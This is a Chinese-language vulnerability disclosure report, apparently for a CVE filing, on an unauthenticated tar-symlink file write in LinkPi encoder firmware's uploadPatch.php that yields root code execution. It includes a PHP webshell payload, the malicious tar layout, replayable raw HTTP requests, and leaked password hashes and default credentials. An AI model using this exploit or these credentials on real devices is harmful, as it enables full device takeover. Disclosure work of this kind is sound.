# VULN-uploadpatch-tar-symlink-rce —— LinkPi 20260930 多机型（6/28 机型 PASS，一 ID 一根因）：`/link/upd/uploadPatch.php` 未认证 tar 符号链接穿越任意文件写（写 webroot 得 root RCE）

> **一 ID 一根因**：同一 ID 跨机型为同一根因，CVE 申请计一个 CVE，受影响机型在 affected 中逐机型列出。本文件是它的聚合文档。

- **受影响机型（6/28，均 PASS）**：enc1, enc1v2, enc2, enc5, enc9, encsh
- **代表机型**：`enc1`（HI3520DV400）——本目录 `poc/VULN-uploadpatch-tar-symlink-rce.py`、`evidence/VULN-uploadpatch-tar-symlink-rce.pcap` 取自该机型
- **证据**：`evidence/VULN-uploadpatch-tar-symlink-rce.pcap`（50 帧，sha256 `67168f9d45cc03b0e0b35d8508da0a5766ffdf236764ecb359b6337b6b8f26c5`，nonce `RV-d6f10f0ac6bf1282a3685ebe`）；`poc/VULN-uploadpatch-tar-symlink-rce.py`
- **估计严重度**：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）
- **未列入机型（22/28）**：ahd01, c3531dv200, dec2, dp01, enc1pro, enc1v3, enc2v2_hi3531dv200, enc2v2_ss528, enc2v3, enc4_hi3531dv200, enc4_ss528, enc4s, enc4sp, enc5v2, enc8, encs1, encs1pro, encshv2, mini, rec1, uvc2, vga1（未取得 PASS 校验，不计入本 ID 的受影响机型声明）

## 受影响机型与逐机型证据（6/28）

| # | 机型 | 芯片 | 结论 | 校验时间 (UTC) | PCAP 帧数 | manifest 证据摘要 |
|---|---|---|---|---|---|---|
| 1 | enc1 | HI3520DV400 | PASS | 2026-12-19T15:43:00Z | 50 | GET /up_71d32144.php?c=id -> 'UPPATCH_RV-d6f10f0ac6bf1282a3685ebe_71d32144\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1 |
| 2 | enc1v2 | HI3520DV400 | PASS | 2026-12-20T02:10:46Z | 50 | GET /up_51068442.php?c=id -> 'UPPATCH_RV-b3edeea07dbc06030df08ea7_51068442\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1 |
| 3 | enc2 | HI3531DV100 | PASS | 2026-12-20T02:07:50Z | 50 | GET /up_1a514457.php?c=id -> 'UPPATCH_RV-ceac814772ef93b6f51aa10a_1a514457\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1 |
| 4 | enc5 | HI3531DV100 | PASS | 2026-12-20T02:20:50Z | 50 | GET /up_492fa8bc.php?c=id -> 'UPPATCH_RV-15584f7ee6250b83d46ba7ad_492fa8bc\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1 |
| 5 | enc9 | HI3531DV100 | PASS | 2026-12-20T02:18:29Z | 50 | GET /up_4566fd2f.php?c=id -> 'UPPATCH_RV-344bd6605d4337baa9f19c99_4566fd2f\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1 |
| 6 | encsh | HI3521DV100 | PASS | 2026-12-20T02:03:49Z | 50 | GET /up_72382faf.php?c=id -> 'UPPATCH_RV-4fd693dd7187533c67a74177_72382faf\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1 |

> 逐机型的完整证据（pcap/poc/report/MANIFEST.json）保留在 28 个机型交付目录 `linkpi_<model>_20260930/`。

---

以下为代表机型 `enc1` 的完整复现报告（原文）：

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC1（HI3520DV400，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:8f173edaae23126ea4aec72b9f55462f92427ef4f4e5827d5d1d2108e702548b`）
- 发现来源：本轮自审（`/link/webflex/link/upd/uploadPatch.php`，未 include `session.php`）
- 漏洞组件：`/link/webflex/link/upd/uploadPatch.php`（无 `session.php`、无任何认证）
- 根因：
  - 处理器把分片上传写成 `/link/update/update.tar`，md5 自洽校验（`fileMd5` 由客户端提交）后执行
    `tar xf '/link/update/update.tar' link/config/hardware.json allow.json -C /tmp/ 2>/dev/null`
    （`uploadPatch.php` 第 100 行，vendor BusyBox v1.20.2 tar）。
  - 代码以为只按成员名提取两个文件，但 BusyBox tar 允许归档里的 `allow.json` 是**符号链接**；
    随后的成员 `allow.json/<probe>.php` 会沿该符号链接写出 `/tmp`。把 `allow.json` 指向
    `/link/webflex`，即把任意 PHP 文件写进 nginx webroot（php-fpm 以 `-R` root 运行）。
  - 末尾的机型/版本校验也被绕过：`/tmp/allow.json` 实际是目录，`file_get_contents()` 返回
    false，`json_decode()` 为 null，`(int)null = 0` 不大于当前版本，校验通过并返回
    `{"success":true,"upload":"0",...}`。
- 触发：未认证 multipart `POST /link/upd/uploadPatch.php`，字段
  `chunkCount=1&chunkIndex=0&chunkSize=<n>&fileSize=<n>&fileMd5=<md5>`、
  `fileBlob=@update.tar`；tar 内容：
  `allow.json`（symlink → `/link/webflex`）+ `allow.json/<probe>.php`（webshell）。
- 可观察现象：
  - 对照 1：未认证 `GET /dashboard.php` → 302 `/login.php`（`session.php` 门存在）
  - 对照 2：触发前 `GET /<probe>.php` → **404**
  - 触发：上传返回 `{"success":true,"done":true,"upload":"0","file":"\/link\/update\/update.tar","md5":"..."}`
  - 读回：`GET /<probe>.php?c=id` → **200**，
    `UPPATCH_RV-d6f10f0ac6bf1282a3685ebe_71d32144|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)`
- 证据：`evidence/VULN-uploadpatch-tar-symlink-rce.pcap`（50 帧）、
  `poc/VULN-uploadpatch-tar-symlink-rce.py`、本报告
- 估计严重度：CWE-59（符号链接跟随）/ CWE-434 → root 代码执行，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 前置条件与边界

- 需要的配置：无。`/link/update` 存在（0777），`/link/webflex` 可写，php-fpm 为 root，vendor
  BusyBox tar 1.20.2 随 rootfs 提供。
- 触发条件：访问 Web 端口 80；`uploadPatch.php` 在 web root 下，nginx `location ~\.php$` 可达。
- 不依赖会话、不依赖 `$_FILES` 的文件名扩展名（tar 为 `update.tar`，扩展名白名单只在前端 JS）。
- 不依赖设备重启。另有一条“按设计”的升级链：上传任意 `update.tar` 后重启，`/link/shell/update.sh`
  会 `tar -xof /link/update/update.tar -C /` 且不验签（本轮已确认源码，未在容器内实测重启链，
  因为容器不跑 vendor `init.sh`；本 PoC 走的是 uploadPatch 自身提取步骤，无需重启）。
- 与已交付条目的关系：与 `VULN-uploadres-traversal-rce`（`uploadRes.php` 的 `fileName` 路径穿越）
  和 `VULN-uploadconf-tzselect-rce`（`uploadConf.php` 的 zip + `tzselect`）是**不同端点、不同根因**；
  与 `VULN-relay-saveconfigfile-filewrite-rce` 同样不同端点。

## 3. 复现环境

- 固件/镜像同 `REPORT-CVE-2026-155911.md` §3：
  - 固件 zip sha256 `49da4ff840d53b0d387c6ef12e64fa16cca16b1b307d5b282749b4fe90cb0e90`；
    `rootfs.img` sha256 `b04bb2e636de9803542e8154d771b975e0bb29cf4d176fe4e6a5329519b48920`
  - 镜像 `linkpi-enc1:20260930`，digest
    `sha256:8f173edaae23126ea4aec72b9f55462f92427ef4f4e5827d5d1d2108e702548b`
  - `docker run -itdP` 只发布 80/tcp；nginx/1.22.1、PHP/8.0.28、php-fpm `-R`（root）、BusyBox 1.20.2
- 源码要点：
  - `link/upd/uploadPatch.php` 第 40 行 `$finalFile = "/link/update/update.tar";`
  - 第 100 行 `exec("tar xf " . escapeshellarg($finalFile) . " link/config/hardware.json allow.json -C /tmp/ 2>/dev/null", ...)`
  - 第 103–126 行：读 `/tmp/link/config/hardware.json` 比较 `fac`；读 `/tmp/allow.json` 比较版本
  - BusyBox tar 实测：归档内 `allow.json` 为 symlink 时，`allow.json/<file>` 成员经符号链接写穿

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc1_20260930 <image>
PORT=$(docker port linkpi_enc1_20260930 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-uploadpatch-tar-symlink-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-uploadpatch-tar-symlink-rce \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 每次运行使用随机文件名（`up_<8hex>.php`），4 个请求均带 `X-Repro-Nonce`：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /up_71d32144.php` | 404（对照） |
| 3 | `POST /link/upd/uploadPatch.php`（multipart，tar 含 symlink） | 200 `{"success":true,"upload":"0",...}` |
| 4 | `GET /up_71d32144.php?c=id` | 200 `UPPATCH_<nonce>_71d32144\|REMOTE=192.168.65.1\|uid=0(root) ...` |

上传的 tar（PoC 内用 Python `tarfile` USTAR 生成）：

| 成员 | 类型 | 内容 |
|---|---|---|
| `allow.json` | symlink | → `/link/webflex` |
| `allow.json/up_71d32144.php` | 普通文件 | `<?php echo "UPPATCH_<nonce>_71d32144\|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "\|"; system($_GET["c"] ?? "id"); ?>` |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-d6f10f0ac6bf1282a3685ebe
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=5bf456fb00ed8075474847ab9367fe92; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /up_<hex>.php` → 404

```http
GET /up_71d32144.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-d6f10f0ac6bf1282a3685ebe
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：触发：未认证 `POST /link/upd/uploadPatch.php`（multipart，tar 里有 symlink `allow.json -> /link/webflex` + 目录成员 `allow.json/up_<hex>.php`）

```http
POST /link/upd/uploadPatch.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 10979
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vuln94b4df5470ac4d9dafa72607d1bd2bfb
X-Repro-Nonce: RV-d6f10f0ac6bf1282a3685ebe
Connection: close

<body 构造（multipart/form-data，共 10 979 字节；各行为 CRLF 换行，<bnd> 即上面 Content-Type 里的 boundary 值）>
Content-Type: multipart/form-data; boundary=----vuln<bnd>

------vuln<bnd>
Content-Disposition: form-data; name="chunkCount"

1
------vuln<bnd>
Content-Disposition: form-data; name="chunkIndex"

0
------vuln<bnd>
Content-Disposition: form-data; name="chunkSize"

<tar 字节数>
------vuln<bnd>
Content-Disposition: form-data; name="fileSize"

<tar 字节数>
------vuln<bnd>
Content-Disposition: form-data; name="fileMd5"

<md5(tar)>
------vuln<bnd>
Content-Disposition: form-data; name="fileBlob"; filename="update.tar"
Content-Type: application/octet-stream

<update.tar：make_tar() 生成的 USTAR：
   成员 1  allow.json                 type=SYMLINK, linkname=/link/webflex, mode 0777
   成员 2  allow.json/up_<hex>.php    mode 0644，内容为 PHP
          <?php echo "<marker>|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "|";
                 system($_GET["c"] ?? "id"); ?> >
------vuln<bnd>--
（完整原始 body 见抓包；tar 由 poc 的 make_tar() 生成）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"success":true,"done":true,"upload":"0","file":"\/link\/update\/update.tar","md5":"c6f7542f1fa54d95b97bdcfe46cd45c4"}
```

### 第 4 步：读回：`GET /up_<hex>.php?c=id` → 200 `uid=0(root)`（ENC1）；ENC1V3/MINI 因 BusyBox 拒 symlink 返回 404（见正文）

```http
GET /up_71d32144.php?c=id HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-d6f10f0ac6bf1282a3685ebe
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

UPPATCH_RV-d6f10f0ac6bf1282a3685ebe_71d32144|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)
```

## 5. 判定依据（证据）

### 5.1 PCAP

- `evidence/VULN-uploadpatch-tar-symlink-rce.pcap`：**50 帧**；
  sha256 `67168f9d45cc03b0e0b35d8508da0a5766ffdf236764ecb359b6337b6b8f26c5`
- nonce：`RV-d6f10f0ac6bf1282a3685ebe`（MANIFEST 同名；PCAP 原始字节中 4 处 `X-Repro-Nonce`
  头 + 2 处请求/响应体内的 `UPPATCH_RV-d6f10f0ac6bf1282a3685ebe_*` 标记，共 6 处）
- 抓包：iface `lo0`，filter `tcp port 57056`
- 帧序列：请求 5/17/30/43，响应 7（302）/19（404）/33（200）/45（200）；4 条 TCP 会话（50 帧）

### 5.2 关键响应

- 上传响应（PCAP 第 33 帧）：
  `{"success":true,"done":true,"upload":"0","file":"\/link\/update\/update.tar","md5":"c6f7542f1fa54d95b97bdcfe46cd45c4"}`
- 读回响应（PCAP 第 45 帧）：
  `UPPATCH_RV-d6f10f0ac6bf1282a3685ebe_71d32144|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)`
  —— 证明符号链接成员把 PHP 写进 `/link/webflex`，nginx → php-fpm 以 root 执行，且客户端地址为
  非回环的 192.168.65.1

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 触发前 `GET /up_*.php` | 404 | 404 |
| 触发 | 未认证 multipart 上传 symlink tar | 200 `success=true` | 200 `{"success":true,...}` |
| 读回 | `GET /up_*.php?c=id` | 200 含 nonce 标记 + root id + 非回环来源 | 200 全部命中 |

## 7. 本轮其他已测候选（未出条目，如实记录）

- `Link\Api\*` 逐一评估（`monitor.php` 派发器，已交付 `VULN-monitor-api-auth-bypass-rce`）：
  除 `System::set_ntpd`（已交付）与 `System::set_sys_date`（同一派发器内的第二个注入点，
  已在该报告 docstring 记录）外，`disk/encoder/layout/ndi/output/overlay/record/stream` 的
  文件/命令调用参数都不是请求可控的任意路径或命令；`User::lph_login` 用原始 md5 哈希当
  口令（`passwd != stored_md5`）且 `link_verify(false)` 可跳过，配合未认证可读的
  `/config/passwd.json` 可换到 L/P/H-HASH 会话，但它与已交付的 `monitor.php` 免鉴权派发器
  同源，且通过 `/link/<Class>/<func>` 还需 `verify=true` 的 Digest（verify.php 硬编码
  admin:admin，属已交付默认口令范畴），不单独出条目。
- `Local::checkLocalhost()` 用 `REMOTE_ADDR` 判 127.0.0.1/::1，经发布端口访问无法满足；
  未发现经 nginx 伪造的途径（无 `X-Forwarded-For` 读取）。
- 登录/会话：`login.php`/`action.php` 的账号比对为 `md5($passwd)`，无 `0e` 魔术哈希；
  `superadmin` 哈希 `8136684ebace0b40094d37aecf66269f` 用 23.6 万词字典 + 常见变体与
  linkpi/enc1 组合未命中；`session.php` 仅按 `$_SESSION['login']` in_array 判断；登出仅清除；
  PHP session 设置未在 php.ini 覆盖（默认 `session.save_path`），未发现可预测/固定会话。
- `.htaccess` 改写：源码中 `file_put_contents` 写 `.htaccess` 只有 `root/setLphAuth`（经
  `relay.php`，已记录），无其它未认证入口。
- 路径/文件泄露：`/config/` 目录列表 403，但文件可未认证直读（`passwd.json` 哈希、
  `config.json`、`netManager.json`、`push.json`、`rtmp.conf` 等默认值，未含有效凭据）；
  `/.htaccess`、`/.gitignore` 200；`/res/` `/usb/` `/files/` `/timezone/` `/alarm/` 为
  JSON autoindex；未发现 `.bak/.swp/.zip` 或源码泄露；`uploadStorage.php` 限制在 `/root/usb`
  且拒绝 `..`；未发现 PUT/OPTIONS 或 PATH_INFO/%00 绕过。
- nginx 附加端口：镜像内 nginx 还监听 1935（rtmp）、8888（rtmp stat/control）、8801/8802、
  88（反代 80）以及 `/RPC*` 反代到 127.0.0.1:6001+（容器内无后端监听），镜像仅 EXPOSE 80，
  `docker run -itdP` 下外部不可达，未计 PASS。
- `/etc/shadow` 含 root DES 哈希（`gddJ/I./SiYFM`），因容器未启动 telnet/ssh 且仅发布 80，
  无法按契约实测网络可达，仅记录为候选。

## 8. 参考

- 固件 `/link/webflex/link/upd/uploadPatch.php`、`/link/shell/update.sh`
  （20260930 rootfs 原始文件）
- `REPORT-VULN-uploadres-traversal-rce.md`（同目录不同端点/根因）
